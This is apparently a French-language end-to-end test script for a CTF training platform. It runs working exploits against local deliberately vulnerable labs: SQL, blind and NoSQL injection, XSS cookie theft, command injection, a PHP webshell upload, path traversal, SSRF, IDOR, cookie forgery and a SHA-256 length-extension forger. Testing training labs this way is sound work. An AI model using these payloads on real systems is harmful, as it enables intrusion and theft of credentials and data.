"""Test bout-en-bout de CHRONOS :
  1. Exploite chaque faille de l'intranet VulnCorp (flag en clair, sauf les 3
     quêtes de reconnaissance faciles où il reste encodé en Base64).
  2. Avec un compte CTFd jetable : résout la quête tutoriel (gratuite, donne du
     mana), boit une potion d'indice (vérifie la perte de points), résout toutes
     les quêtes Web avec le flag complet flag{...} et toutes les quêtes
     Cryptographie avec le flag SANS enveloppe (les deux écritures doivent être
     acceptées), vérifie que l'explication (Solution) n'apparaît qu'après la
     résolution, puis supprime le compte jetable.

Pré-requis : CTFd (8000) et l'intranet (5000) démarrés.
Usage : ctfd\\.venv\\Scripts\\python test_e2e.py
"""

import base64
import hashlib
import itertools
import re
import struct
import sys
import time
import uuid

import requests

from challenges_data import CHALLENGES, FLAGS, VULN_URL, WEB_KEYS, WEB2_KEYS, wrapped

CTFD = "http://127.0.0.1:8000"
FLAG_RE = re.compile(r"flag\{[^}<]+\}")
B64_TOKEN_RE = re.compile(r"[A-Za-z0-9+/]{16,}={0,2}")


def extract_flag(text):
    """Trouve un flag dans `text` : soit littéralement en clair (flag{...}), soit
    encodé en Base64 (les quêtes de reconnaissance faciles seulement) -- décodé ici."""
    text = text or ""
    m = FLAG_RE.search(text)
    if m:
        return m.group(0)
    for tok in B64_TOKEN_RE.findall(text):
        try:
            decoded = base64.b64decode(tok, validate=True).decode("utf-8")
        except Exception:
            continue
        m = FLAG_RE.search(decoded)
        if m:
            return m.group(0)
    return None


def exploit():
    s = requests.Session()
    v = VULN_URL
    got = {}
    got["source"] = extract_flag(s.get(f"{v}/lab/source").text)
    robots = s.get(f"{v}/robots.txt").text
    hidden = re.search(r"Disallow: (/zone[^\s]+)", robots).group(1)
    got["robots"] = extract_flag(s.get(v + hidden).text)
    got["headers"] = extract_flag(s.get(f"{v}/lab/headers").headers.get("X-Flag"))
    pwd = re.search(r'pwd === "([^"]+)"', s.get(f"{v}/lab/js-login").text).group(1)
    got["jslogin"] = extract_flag(s.get(f"{v}/lab/js-login/secret", params={"pwd": pwd}).text)
    assert extract_flag(s.get(f"{v}/lab/cookie").text) is None, "cookie: flag visible sans exploit"
    got["cookie"] = extract_flag(requests.get(f"{v}/lab/cookie", cookies={"role": "admin"}).text)
    assert extract_flag(s.get(f"{v}/lab/idor/profile?id=3").text) is None
    got["idor"] = extract_flag(s.get(f"{v}/lab/idor/profile?id=1").text)
    assert extract_flag(s.post(f"{v}/lab/sqli", data={"username": "admin", "password": "x"}).text) is None
    got["sqli"] = extract_flag(s.post(f"{v}/lab/sqli", data={"username": "admin'--", "password": "x"}).text)
    assert extract_flag(s.get(f"{v}/lab/xss", params={"q": "chat"}).text) is None
    got["xss"] = extract_flag(s.get(f"{v}/lab/xss", params={"q": "<script>alert(1)</script>"}).text)
    assert extract_flag(s.get(f"{v}/lab/traversal/view?file=bienvenue.txt").text) is None
    blocked = s.get(f"{v}/lab/traversal/view", params={"file": "../../app.py"}).text
    assert "Hors du terrain" in blocked, "garde-fou traversal inactif"
    got["traversal"] = extract_flag(s.get(f"{v}/lab/traversal/view", params={"file": "../secret/flag.txt"}).text)
    assert extract_flag(s.post(f"{v}/lab/cmd", data={"host": "127.0.0.1"}).text) is None
    got["cmdi"] = extract_flag(s.post(f"{v}/lab/cmd", data={"host": "127.0.0.1; cat flag.txt"}).text)
    for k, val in got.items():
        assert val == wrapped(k), f"exploit {k}: obtenu {val!r}, attendu {wrapped(k)!r}"
    print(f"[ok] intranet VulnCorp : {len(got)} flags extraits et décodés")
    return got


def _find_flag(text):
    m = FLAG_RE.search(text or "")
    return m.group(0) if m else None


def _extract_bool_blind(url, param, prefix, max_len=60):
    """Oracle booléen : "Disponible"/"Indisponible". Extrait caractère par
    caractère via substr(...) = 'X', comme documenté dans le cours."""
    import string

    charset = string.ascii_letters + string.digits + "{}_!"
    flag = ""
    for i in range(1, max_len + 1):
        found = None
        for c in charset:
            payload = f"{prefix}' AND substr((SELECT value FROM secrets WHERE id=1),{i},1)='{c}"
            r = requests.get(url, params={param: payload})
            if "Disponible" in r.text:
                found = c
                break
        if not found:
            break
        flag += found
        if flag.endswith("}"):
            break
    return flag


def _extract_time_blind(url, param, delay=0.25, max_len=60):
    """Oracle temporel : recherche binaire sur le code ASCII via unicode(substr(...))."""
    flag = ""
    for i in range(1, max_len + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi + 1) // 2
            payload = (
                f"x' OR (SELECT CASE WHEN unicode(substr((SELECT value FROM secrets WHERE id=1),{i},1)) >= {mid} "
                f"THEN SLEEP({delay}) ELSE 0 END)-- "
            )
            t0 = time.time()
            requests.get(url, params={param: payload})
            elapsed = time.time() - t0
            if elapsed >= delay * 0.7:
                lo = mid
            else:
                hi = mid - 1
        ch = chr(lo)
        flag += ch
        if ch == "}":
            break
    return flag


_SHA256_K = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
]
_MASK32 = 0xFFFFFFFF


def _rotr(x, n):
    return ((x >> n) | (x << (32 - n))) & _MASK32


def _sha256_compress(state, block):
    """Une passe de la fonction de compression SHA-256 -- permet de REPRENDRE
    un hash depuis son état final (= le mac publié) sans connaître le secret,
    exactement ce qu'une attaque d'extension de longueur exploite."""
    w = list(struct.unpack(">16L", block)) + [0] * 48
    for i in range(16, 64):
        s0 = _rotr(w[i - 15], 7) ^ _rotr(w[i - 15], 18) ^ (w[i - 15] >> 3)
        s1 = _rotr(w[i - 2], 17) ^ _rotr(w[i - 2], 19) ^ (w[i - 2] >> 10)
        w[i] = (w[i - 16] + s0 + w[i - 7] + s1) & _MASK32
    a, b, c, d, e, f, g, h = state
    for i in range(64):
        s1 = _rotr(e, 6) ^ _rotr(e, 11) ^ _rotr(e, 25)
        ch = (e & f) ^ (~e & g)
        t1 = (h + s1 + ch + _SHA256_K[i] + w[i]) & _MASK32
        s0 = _rotr(a, 2) ^ _rotr(a, 13) ^ _rotr(a, 22)
        maj = (a & b) ^ (a & c) ^ (b & c)
        t2 = (s0 + maj) & _MASK32
        h, g, f, e, d, c, b, a = g, f, e, (d + t1) & _MASK32, c, b, a, (t1 + t2) & _MASK32
    return tuple((s + x) & _MASK32 for s, x in zip(state, (a, b, c, d, e, f, g, h)))


def _md_padding(total_len):
    pad = b"\x80" + b"\x00" * ((56 - (total_len + 1) % 64) % 64)
    return pad + struct.pack(">Q", total_len * 8)


def _sha256_length_extend(known_mac_hex, known_total_len, extension):
    """Depuis un (message, mac) connu et la longueur TOTALE hashée (secret +
    message), calcule le mac d'un message étendu sans connaître le secret."""
    state = struct.unpack(">8L", bytes.fromhex(known_mac_hex))
    glue = _md_padding(known_total_len)
    new_total_len = known_total_len + len(glue) + len(extension)
    data = extension + _md_padding(new_total_len)
    for i in range(0, len(data), 64):
        state = _sha256_compress(state, data[i : i + 64])
    return glue, "".join(f"{x:08x}" for x in state)


def exploit_web2():
    """Exploite chaque quête portée du Grimoire de Polygone et renvoie son flag
    (forme complète CHRONOS{...}), exactement selon la technique documentée
    dans chaque quête."""
    got = {}

    # p_sqli : auth bypass par commentaire SQL.
    r = requests.post("http://127.0.0.1:5001/", data={"username": "admin' --", "password": "x"})
    got["p_sqli"] = _find_flag(r.text)

    # p_sqli_bb : oracle booléen, extraction caractère par caractère.
    got["p_sqli_bb"] = _extract_bool_blind("http://127.0.0.1:5009/", "sku", "A100")

    # p_sqli_bt : oracle temporel, recherche binaire sur le code ASCII.
    got["p_sqli_bt"] = _extract_time_blind("http://127.0.0.1:5010/", "code")

    # p_sqli_nosql : injection d'opérateur Mongo ($ne), puis token sur /api/admin.
    r = requests.post(
        "http://127.0.0.1:5011/api/login",
        json={"username": "admin", "password": {"$ne": None}},
    )
    token = r.json()["token"]
    r = requests.get("http://127.0.0.1:5011/api/admin", headers={"Authorization": f"Bearer {token}"})
    got["p_sqli_nosql"] = _find_flag(r.text)

    # p_xss : paste stocké + signalement (bot simulé), flag sur /leaks.
    r = requests.post(
        "http://127.0.0.1:5002/paste",
        data={"title": "t", "content": "<script>fetch('/collect?c='+document.cookie)</script>"},
    )
    paste_id = re.search(r"/paste/(\d+)", r.text).group(1)
    requests.post("http://127.0.0.1:5002/report", data={"paste_id": paste_id})
    got["p_xss"] = _find_flag(requests.get("http://127.0.0.1:5002/leaks").text)

    # p_xss_easy : réfléchie, sans filtre.
    r = requests.get("http://127.0.0.1:5014/", params={"msg": "<script>alert(1)</script>"})
    got["p_xss_easy"] = _find_flag(r.text)

    # p_xss_hard : contournement liste noire (onfocus+autofocus) + CSP unsafe-inline.
    r = requests.post(
        "http://127.0.0.1:5015/petition",
        data={"title": "t", "content": '<input autofocus onfocus="fetch(`/collect?c=`+document.cookie)">'},
    )
    petition_id = re.search(r"/petition/(\d+)", r.text).group(1)
    requests.post("http://127.0.0.1:5015/submit", data={"petition_id": petition_id})
    got["p_xss_hard"] = _find_flag(requests.get("http://127.0.0.1:5015/leaks").text)

    # p_cmdi : injection de commande simulée.
    r = requests.post("http://127.0.0.1:5003/", data={"host": "127.0.0.1; cat /flag.txt"})
    got["p_cmdi"] = _find_flag(r.text)

    # p_php_eval : injection de code PHP via eval() (simulé).
    got["p_php_eval"] = _find_flag(
        requests.get("http://127.0.0.1:5022/", params={"expr": "system('cat /flag.txt')"}).text
    )

    # p_php_upload : upload d'un webshell PHP (simulé) puis exécution.
    requests.post("http://127.0.0.1:5023/", files={"f": ("shell.php", "<?php system($_GET['c']); ?>")})
    got["p_php_upload"] = _find_flag(
        requests.get("http://127.0.0.1:5023/uploads/shell.php", params={"c": "cat /flag.txt"}).text
    )

    # p_php_filter : filtre "<?" contourné par la balise héritée <script language="php">.
    requests.post(
        "http://127.0.0.1:5024/",
        files={"f": ("bypass.php", '<script language="php">system("cat /flag.txt");</script>')},
    )
    got["p_php_filter"] = _find_flag(requests.get("http://127.0.0.1:5024/uploads/bypass.php").text)

    # p_lfi : traversal classique.
    got["p_lfi"] = _find_flag(requests.get("http://127.0.0.1:5004/", params={"page": "../secret/flag.txt"}).text)

    # p_lfi_easy : os.path.join + chemin absolu.
    got["p_lfi_easy"] = _find_flag(requests.get("http://127.0.0.1:5016/", params={"livre": "/flag.txt"}).text)

    # p_lfi_hard : filtre anti-traversal en une seule passe, contourné.
    got["p_lfi_hard"] = _find_flag(requests.get("http://127.0.0.1:5017/", params={"doc": "....//....//flag.txt"}).text)

    # p_ssrf : pivot vers le service interne (nom résolu par common_quests.py).
    r = requests.get("http://127.0.0.1:5005/", params={"url": "http://ssrf-internal:5000/internal/flag"})
    got["p_ssrf"] = _find_flag(r.text)

    # p_ssrf_easy : panneau admin local, port donné par robots.txt.
    r = requests.get("http://127.0.0.1:5018/", params={"url": "http://127.0.0.1:5091/admin"})
    got["p_ssrf_easy"] = _find_flag(r.text)

    # p_ssrf_hard : alias réseau hérité non couvert par la liste noire.
    r = requests.get("http://127.0.0.1:5019/", params={"url": "http://legacy-api-gateway:5000/internal/flag"})
    got["p_ssrf_hard"] = _find_flag(r.text)

    # p_idor : connecté en alice, IDOR vertical vers l'id admin (1337).
    s = requests.Session()
    s.post("http://127.0.0.1:5006/", data={"username": "alice", "password": "alicepass123"})
    got["p_idor"] = _find_flag(s.get("http://127.0.0.1:5006/api/user/1337/profile").text)

    # p_idor_easy : aucune authentification, reçu #1.
    got["p_idor_easy"] = _find_flag(requests.get("http://127.0.0.1:5012/recu/1").text)

    # p_idor_hard : fuite d'UUID via l'annuaire, puis IDOR en lecture.
    r = requests.post(
        "http://127.0.0.1:5013/api/login",
        json={"nom": "Alice la Marchande", "password": "alicepass123"},
    )
    alice_token = r.json()["token"]
    annuaire = requests.get("http://127.0.0.1:5013/api/annuaire", params={"nom": "chancelier"}).json()
    chancelier_uuid = annuaire["resultats"][0]["uuid"]
    r = requests.get(
        f"http://127.0.0.1:5013/api/registre/{chancelier_uuid}",
        headers={"Authorization": f"Bearer {alice_token}"},
    )
    got["p_idor_hard"] = _find_flag(r.text)
    # Vérifie aussi que l'écriture, elle, est bien protégée (403 attendu).
    patch = requests.patch(
        f"http://127.0.0.1:5013/api/registre/{chancelier_uuid}",
        headers={"Authorization": f"Bearer {alice_token}"},
        json={"notes_privees": "test"},
    )
    assert patch.status_code == 403, f"p_idor_hard: PATCH aurait dû être refusé ({patch.status_code})"

    # p_bruteforce : mot de passe admin connu de la wordlist (dolphin99).
    r = requests.post("http://127.0.0.1:5007/", data={"username": "admin", "password": "dolphin99"})
    got["p_bruteforce"] = _find_flag(r.text)

    # p_session : cookie non signé, décodé/modifié/réencodé en role=admin.
    s = requests.Session()
    s.post("http://127.0.0.1:5008/", data={"username": "alice", "password": "alicepass123"})
    forged = base64.urlsafe_b64encode(b'{"user": "alice", "role": "admin"}').decode()
    r = requests.get("http://127.0.0.1:5008/admin", cookies={"token": forged})
    got["p_session"] = _find_flag(r.text)

    # cr_hashtrunc : brute force local d'une collision sur le préfixe publié (16 bits).
    prefix = requests.get("http://127.0.0.1:5020/", params={"format": "json"}).json()["published_prefix"]
    candidate = next(c for c in (str(i) for i in itertools.count()) if hashlib.sha256(c.encode()).hexdigest().startswith(prefix))
    r = requests.post("http://127.0.0.1:5020/verify", json={"candidate": candidate})
    assert r.json()["ok"], f"cr_hashtrunc: collision refusée pour {candidate!r}"
    got["cr_hashtrunc"] = wrapped("cr_hashtrunc") if r.json()["ok"] else None

    # cr_hashext : extension de longueur pure Python (pas de secret requis).
    oracle = requests.get("http://127.0.0.1:5021/", params={"format": "json"}).json()
    total_len = oracle["secret_length"] + len(oracle["message"].encode())
    glue, forged_mac = _sha256_length_extend(oracle["mac"], total_len, b";role=admin")
    forged_message = oracle["message"].encode() + glue + b";role=admin"
    r = requests.post("http://127.0.0.1:5021/verify", json={"message_hex": forged_message.hex(), "mac": forged_mac})
    assert r.json()["ok"], f"cr_hashext: forgerie refusée (mac={forged_mac})"
    got["cr_hashext"] = wrapped("cr_hashext") if r.json()["ok"] else None

    for k, val in got.items():
        assert val == wrapped(k), f"exploit {k}: obtenu {val!r}, attendu {wrapped(k)!r}"
    print(f"[ok] Grimoire de Polygone + oracles crypto : {len(got)} flags extraits")
    return got


def ctfd_session(name, password, email=None):
    s = requests.Session()
    if email:
        page = s.get(f"{CTFD}/register").text
        nonce = re.search(r'name="nonce"[^>]*value="([^"]+)"', page).group(1)
        r = s.post(f"{CTFD}/register", data={"name": name, "email": email, "password": password, "nonce": nonce})
    else:
        page = s.get(f"{CTFD}/login").text
        nonce = re.search(r'name="nonce"[^>]*value="([^"]+)"', page).group(1)
        r = s.post(f"{CTFD}/login", data={"name": name, "password": password, "nonce": nonce})
    assert r.ok and "/challenges" in r.url or "/challenges" in s.get(f"{CTFD}/challenges").url
    csrf = re.search(r'csrfNonce\'?"?\s*:\s*"([^"]+)"', s.get(f"{CTFD}/challenges").text).group(1)
    s.headers["CSRF-Token"] = csrf
    return s


def scoreboard_score(name):
    data = requests.get(f"{CTFD}/api/v1/scoreboard").json()["data"]
    for row in data:
        if row["name"] == name:
            return row["score"]
    return 0


def main():
    web_flags = exploit()
    web2_flags = exploit_web2()
    by_key = {c["key"]: c for c in CHALLENGES}
    name = "test-" + uuid.uuid4().hex[:8]
    try:
        run_ctfd(web_flags, web2_flags, by_key, name)
    finally:
        cleanup()


def cleanup():
    admin = ctfd_session("admin", "Admin123!")
    users = admin.get(f"{CTFD}/api/v1/users", params={"view": "admin", "per_page": 100}).json()["data"]
    for u in users:
        if u["name"].startswith("test-"):
            assert admin.delete(f"{CTFD}/api/v1/users/{u['id']}", json={}).json()["success"]
            print(f"[ok] compte de test {u['name']} supprimé")


def submit(s, chal_id, submission):
    return s.post(
        f"{CTFD}/api/v1/challenges/attempt",
        json={"challenge_id": chal_id, "submission": submission},
    ).json()


def run_ctfd(web_flags, web2_flags, by_key, name):
    s = ctfd_session(name, "testpass123", email=f"{name}@test.local")
    chals = s.get(f"{CTFD}/api/v1/challenges").json()["data"]
    assert len(chals) == len(CHALLENGES), f"{len(chals)} quêtes dans CHRONOS, {len(CHALLENGES)} attendues"
    by_name = {c["name"]: c for c in CHALLENGES}

    # 1) tutoriel d'abord : flag gratuit, donne le mana de départ.
    welcome_api = next(ch for ch in chals if ch["name"] == by_key["welcome"]["name"])
    ok = submit(s, welcome_api["id"], wrapped("welcome"))
    assert ok["data"]["status"] == "correct", ok
    assert scoreboard_score(name) == by_key["welcome"]["value"]
    print("[ok] tutoriel résolu, mana de départ crédité")

    for ch in chals:
        if ch["id"] == welcome_api["id"]:
            continue
        spec = by_name[ch["name"]]
        d = s.get(f"{CTFD}/api/v1/challenges/{ch['id']}").json()["data"]
        assert len(d["hints"]) == 1, f"{ch['name']}: {len(d['hints'])} indices"
        assert d["solution_id"] is None, f"{ch['name']}: explication visible avant résolution"

        before = scoreboard_score(name)
        hint_id = d["hints"][0]["id"]
        cost = d["hints"][0].get("cost", 0)
        unlock = s.post(f"{CTFD}/api/v1/unlocks", json={"target": hint_id, "type": "hints"}).json()
        assert unlock["success"], f"{ch['name']}: potion d'indice refusée {unlock}"
        after_hint = scoreboard_score(name)
        assert after_hint == before - cost, f"{ch['name']}: potion n'a pas coûté {cost} points ({before}->{after_hint})"

        bad = submit(s, ch["id"], "flag{faux}")
        assert bad["data"]["status"] == "incorrect", bad

        # Quêtes Web (intranet + Grimoire de Polygone) : flag complet CHRONOS{...}.
        # Quêtes Cryptographie : flag nu (sans enveloppe) — les deux écritures
        # doivent être acceptées.
        if spec["key"] in WEB_KEYS:
            submission = web_flags[spec["key"]]
        elif spec["key"] in WEB2_KEYS:
            submission = web2_flags[spec["key"]]
        else:
            submission = FLAGS[spec["key"]]
        ok = submit(s, ch["id"], submission)
        assert ok["data"]["status"] == "correct", f"{ch['name']}: {ok}"

        d = s.get(f"{CTFD}/api/v1/challenges/{ch['id']}").json()["data"]
        assert d["solution_id"], f"{ch['name']}: pas d'explication après résolution"
        unlock = s.post(f"{CTFD}/api/v1/unlocks", json={"target": d["solution_id"], "type": "solutions"}).json()
        assert unlock["success"], f"{ch['name']}: déverrouillage de l'explication refusé {unlock}"
        sol = s.get(f"{CTFD}/api/v1/solutions/{d['solution_id']}").json()["data"]
        assert len(sol["html"]) > 20, f"{ch['name']}: explication vide"

    print(f"[ok] CHRONOS : {len(chals)} quêtes résolues, potions testées (coût déduit), explications visibles après résolution")


if __name__ == "__main__":
    try:
        main()
    except AssertionError as e:
        print("[ECHEC]", e)
        sys.exit(1)
